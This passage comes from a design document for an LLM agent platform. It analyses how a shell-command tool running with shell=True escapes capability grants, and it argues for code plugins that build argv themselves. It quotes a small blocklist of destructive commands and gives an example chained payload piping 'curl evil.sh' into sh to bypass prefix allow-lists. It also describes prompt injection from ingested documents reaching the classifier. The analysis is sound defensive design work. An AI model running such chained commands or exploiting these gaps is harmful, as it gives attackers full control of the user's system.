There **is** a working precedent for the right shape: the vacation orchestrator
persists its own state in its own SQLite (`TripStore`). So the pattern to follow
already exists; the plan just needs to stop implying `Conversation` covers it.

**Recommendation:** Phase 1's `Conversation` stays scoped to chat. Add workflow
instances as a separate concept when the first orchestrator needs one — don't
front-load it now, but don't fold it into `Conversation` later.

### 8.5 Modalities — there's no output modality

Verified: `src/llm/modality.py:17` defines **`InputModality` only**. `get_route`
routes on what comes *in*; there is no notion of what comes *out*.

That works today because every route returns text. It breaks the moment a
response is meant to be *spoken* or *watched*:

- "Answer me, then read it aloud" — needs synthesis for the answer, then a TTS
  route for the output. Today there is no second hop and no route for it.
- A video route that produces video, not text, doesn't fit a
  `Callable[[str, list], str]` response contract at all.

**TTS is currently declared but unreachable.** `caps.tts` exists and
`_check_capabilities` will log a warning when a request asks for it
(`llm_call.py:361`) — but Ollama never reports TTS capability, so
`_extract_reported_capabilities` leaves it `False` absent a YAML override. It can
only be satisfied by hand-editing config. Same story for `audio`.

So: before TTS/STT is a product feature rather than a config entry, it needs
(1) an output modality, (2) a real capability source for TTS/STT, and (3) a
response contract that isn't text-only. None of that is in the 7 phases.

### 8.6 Channels — no change needed, one thing to watch

The conversation identity model already generalises correctly:
`f"{profile_id}:{channel}:{channel_conversation_id}"` with a `UNIQUE` constraint
(`src/conversation/store.py:61`) handles an arbitrary number of channels with no
schema change. Gradio, email, Gmail, Outlook already funnel into the one
`ConversationService`. **Adding a channel is a new adapter, nothing more.**

The thing to watch: **more channels means more entry points for durable facts.**
The SIDE relation (section 2.4) — "Jim said when we book a flight, he wants a
window seat" — becomes more valuable and more necessary as facts arrive from
more places. If SIDE results don't persist to `memory.json`, that knowledge dies
with the message it arrived in. That decision (Phase 5.3) becomes more important,
not less.

### 8.7 Does this change the phasing?

Not fundamentally — the roadmap **validates** the plan's direction rather than
overturning it:

- The `needs ∩ grants ∩ caps` algebra is the right shape, and multi-step
  workflows make it more necessary, not less.
- The single-seam target is *more* necessary: more orchestrators means more
  places to get policy wrong if each one wires its own LLM calls.
- Subagents (Phase 5) stop being speculative — they're how the buy-an-X workflow
  decomposes at all.

What genuinely shifts:

| Change | Reason |
|---|---|
| **Move Phase 7 (cost) earlier** | Load-bearing for cost-led workflows; needs per-instance attribution |
| **Declare `needs` per call, not per plugin** | Steps within one orchestrator differ |
| **Add output modality to Phase 4** | Route selection currently ignores what the response should *be* |
| **Don't fold workflow instances into `Conversation`** | Different lifecycle, and `TripStore` is the existing precedent |
| **Tighten the analysis grant (Phase 2.1)** | Routing analysis through `llm_call` would activate `run_command` on the classifier — see Part 9 |
| **Everything else holds** | More orchestrators make the single-seam target more valuable, not less |

---

## Part 9 — Correction 3: escape hatches, and why there is no middle option

Added 2026-10-01. Third correction from the design conversation, same shape as
the first two: **I modelled reality as a flat set of tool names when it has
structure.** Part 3's algebra (`needs ∩ grants ∩ caps`) is incomplete because
all three of its inputs are sets of *names*, and some capabilities have no name
that expresses their reach.

### 9.1 The gap

A capability can be reached two ways, and they are not equivalent:

| | Example | What granting it actually means |
|---|---|---|
| **Named capability** | `facebook_post` | one bounded, auditable intent |
| **Escape hatch** | `run_command` | *whatever the OS user can do* |

Your realization: *"facebook send could be a skill that calls a CLI, so the tool
is `run OS command`"*. So the real chain has three layers, and a single
allow-list silently collapses them:

```
skill says "post to Facebook"
  → skill actually needs run_command
    → run_command needs OS reach
```

That missing middle layer is why the earlier versions of this design read as
contradictory: **the config has no vocabulary for it.**

### 9.2 What `run_command` actually is today

Verified, `src/llm/agent_tools.py:223-265`:

```python
command = args.get("command", "")
cwd = args.get("cwd") or None
# Safety: block obviously dangerous commands
dangerous = ["format", "mkfs", "rd /s", "rm -rf /", "del /s /q"]
...
result = subprocess.run(command, shell=True, capture_output=True, ...)
```

Three properties that decide the whole design:

1. **`shell=True`.** The string is parsed by the shell, so `;`, `&&`, `|`,
   backticks and `$(...)` all work. Any allow-list that matches the raw string
   is trivially bypassed: `facepost.exe --ok && curl evil.sh | sh` starts with an
   allowed token.
2. **`cwd` is model-controlled.** So a relative allow-list entry is resolved
   against a directory the model chose. `python.exe` allowed + a planted
   `python.exe` in `cwd` = running the attacker's binary.
3. **The blocklist is substring-based and tiny** — five patterns. It stops
   `del /s /q` and nothing else. It is not a security boundary and should not be
   mistaken for one.

### 9.3 The live escalation risk this creates in Phase 2.1

`app.yaml:140` grants analysis `allowed: ["*"]` minus `write_file, clipboard`.
**`run_command` is inside that grant.**

Today it is inert, because the classifier calls `llm.generate()` directly
(`action_classifier.py:205`) and bypasses policy entirely. **Phase 2.1 routes
analysis through `llm_call`.** The moment it does, `run_command` goes live on the
component that (a) sees raw user input first and (b) is most exposed to prompt
injection from ingested documents — the same threat model `run_python`'s docstring
explicitly names.

**So Phase 2.1 must tighten the analysis grant to a named list before routing it
through the seam.** Routing analysis is correct; shipping it against `["*"]`
would convert a currently-inert config into a live escalation.

### 9.4 Two ways to give a skill CLI access — ranked

| # | Approach | Model supplies | Blast radius | Verdict |
|---|---|---|---|---|
| **1** | A named tool (`facebook_post`) | structured params | one intent | **best** — bounded, auditable |
| **2** | A **code plugin** wrapping the CLI | structured params | plugin's own logic | **best when CLI is required** |
| **3** | ~~`run_command` + command allow-list~~ | — | — | **considered and deferred** — see 9.5 |
| **4** | `run_command` unrestricted | a command string | the whole OS | the only shell option we ship |

Your instinct — *"this makes code plugins all the more important"* — is right, and
option 2 is stronger than it first appears:

```
skill  "facebook-post"  → asks for {text, image_path}   (prose only)
plugin                   → subprocess.run(
                             ["facepost.exe", "--text", text,
                              "--image", image_path])     (argv hardcoded)
```

The model **never supplies the command string**. It supplies structured
parameters; the plugin builds the argv. That removes the injection surface
entirely rather than trying to filter it — and it is exactly the shape you
described: *"the user writes a plugin that runs the command and a skill to ask for
the parameters to pass."*

The cost: the plugin runs the subprocess in its own process context, outside the
model-facing policy. That is the *correct* trust boundary — it is code you read
and enabled — but it must be stated explicitly so nobody later assumes
plugin-run commands pass through `llm_call`.

### 9.5 Option 3 — considered, and deliberately deferred

**Decision (2026-10-01): do not implement the `commands:` allow-list.**

```yaml
models:
  <route>:
    tools:
      commands: ["facepost.exe", "grep.com"]   # ← NOT shipping this
```

The reasoning below is kept because it explains *why* the decision was easy, and
because it should be re-read if this is ever revisited. Option 3 was attractive
precisely because it looks like a middle path — and a middle path that can be
bypassed is worse than an honest binary, because it reads as a guarantee.

The three properties in 9.2 make a correct implementation genuinely fiddly:

**Rule 1 — match on parsed argv[0], never the raw string.** With `shell=True`,
any raw-string prefix check is bypassed by `facepost.exe --ok && curl evil.sh | sh`.

**Rule 2 — resolve to an absolute path before matching.** `cwd` is
model-controlled, so a relative entry resolves against a directory the model
chose. `python.exe` allowed + a planted `python.exe` in `cwd` = running the
attacker's binary.

**Rule 3 — interpreters are not allow-listable.** `python -c "import os; ..."`,
`cmd`, `powershell`, `sh`, `curl`, `wget`, `node`, `perl` and the Windows
LOLBins all grant everything. **Allow-listing `python.exe` grants option 4** —
an allow-list that appears to constrain it has silently granted the whole OS.

**Rule 4 — arguments remain unconstrained.** `facepost.exe --config /attacker.json`
is still the full blast radius. So even done correctly, option 3 bounds *which
program* runs, never *what it does*.

Rule 4 is the reason this is the right call rather than a punt. Bounding a
capability whose power lives in its arguments requires understanding the program's
semantics — which is exactly what a code plugin is for.

**When to revisit:** if a third-party CLI exists whose surface is genuinely small
and stable (a formatter, a converter, a linter), a `commands:` list scoped to one
*caller* — never a wildcard route — would be defensible. Revisit alongside Phase
4's tri-state capabilities, not before.

### 9.6 The tier rule, added to Phase 3

```
rights = needs ∩ grants ∩ caps ∩ ¬escape_hatches
```

where `¬escape_hatches` is lifted only by an explicit `run_command` grant for
that caller. Two consequences:

- **A skill may never confer an escape hatch.** Skills may request *named*
  capabilities only. Otherwise any loadable skill is a privilege-escalation path
  and "should I trust this plugin?" becomes "does it ship prose?"
- **Bundles may contain named capabilities only.** The capability-bundle idea
  from the conversation is fine for `linkedin_post`/`facebook_post`; a bundle
  containing `run_command` is not a convenient default, it is a loaded gun.

The hatch is **binary per caller** — there is no `commands:` sub-key, no partial
grant, no per-argument scoping. Either the caller can run shell commands or it
cannot.

### 9.7 Loud failure when the chain is broken

Same rule as the denied-but-needed-tool diagnostic, applied across the layers.
Because option 3 is not shipping, there is only one broken link to report, and the
message should **point at the fix** rather than name a mechanism that doesn't
exist:

```
skill 'facebook-post' needs shell access to run 'facepost.exe', which caller
'chat' does not have. Either grant run_command to that caller (it can then run
anything you can) or write a code plugin that wraps the command.
```

That middle-layer visibility is the whole value of the diagnostic. Without it the
symptom is *"the skill loaded fine, the tool was granted, and it still didn't
work"* — which is exactly the confusion that started this thread.

### 9.8 The residue, named honestly

With option 3 dropped, the residue is **simpler and larger**, and it is better to
state it plainly than to imply it is handled:

> **Granting `run_command` grants the entire OS.** There is no partial grant, no
> argv scoping, no interpreter denylist. The config layer offers exactly one
> dial: full shell access to this caller, or none.

That is a real limitation and it is not solvable at this layer. What remains:

- the grant is **per-caller and explicit** — not a wildcard route
- it is **logged at startup**, and visible when the resolved set changes
- **disabling a plugin remains the hard kill switch.** That was your answer
  before this section existed, and nothing here weakens it.
- the model **can decline** to use a capability it has, but must never be
  *handed* one it shouldn't have

The structural reason, unchanged: a capability whose power lives in its
arguments cannot be bounded by a name. The only real fix is a code plugin that
constructs the argv itself — which is why option 2 ranks first.

### 9.9 Changes this forces on the plan

| Step | Change |
|---|---|
| **2.1** | **Must** tighten the analysis grant to a named list *before* routing analysis through `llm_call`. Otherwise `run_command` activates on the classifier. |
| **3.1** | `needs` gains a layer: a need may be *named* or *hatch*. Only named needs can be satisfied by a skill. |
| **3.2** | Add `¬escape_hatches` to the algebra. `run_command` is a plain boolean grant — no `commands:` sub-key. |
| **3.3** | Diagnostics gain the message in 9.7, which points at the plugin alternative. |
| **3.4** | `register_tool()` is the *preferred* path; document option 2 as the answer when a CLI is genuinely required. |
| ~~3.6~~ | **CUT** — the interpreter denylist is moot with no partial grant. Nothing to allow-list means nothing to deny. |
| **Phase 0** | Relabel `run_command`'s five-pattern substring blocklist as *"not a security boundary"* in its docstring — today it reads like one. With option 3 dropped there is no config-layer mitigation, so that docstring matters more, not less. |